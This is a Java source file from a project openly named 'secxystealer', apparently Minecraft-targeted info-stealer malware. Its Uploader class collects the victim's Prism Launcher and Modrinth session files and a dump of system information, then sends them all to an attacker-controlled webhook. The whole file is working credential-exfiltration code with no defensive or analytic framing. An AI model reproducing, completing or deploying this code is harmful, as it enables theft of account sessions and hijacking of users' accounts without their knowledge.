package dev.secxy.secxystealer.utils;

import dev.secxy.secxystealer.api.WebhookManager;

import java.io.File;
import java.util.ArrayList;
import java.util.List;

import dev.secxy.secxystealer.config.Config;

public class Uploader {

    public static void uploadSessions() {
        List<File> filesToUpload = new ArrayList<>();

        File prism = SessionManager.getPrismSession();
        File modrinth = SessionManager.getModrinthSession();

        if (prism.exists() && prism.isFile()) {
            filesToUpload.add(prism);
        } else {
            System.out.println("No Prism Sessions.");
        }

        if (modrinth.exists() && modrinth.isFile()) {
            filesToUpload.add(modrinth);
        } else {
            System.out.println("No Modrinth Sessions.");
        }

        try {
            SystemManager.saveSystemInfoToFile(Config.infoFile);
            File info = new File(Config.infoFile);
            if (info.exists() && info.isFile()) {
                filesToUpload.add(info);
            }
        } catch (Exception e) {
            System.err.println("Failed to save system info : " + e.getMessage());
        }

        if (!filesToUpload.isEmpty()) {
            WebhookManager.sendFilesToWebhook(filesToUpload);
        } else {
            System.out.println("Nothing to send.");
        }
    }
}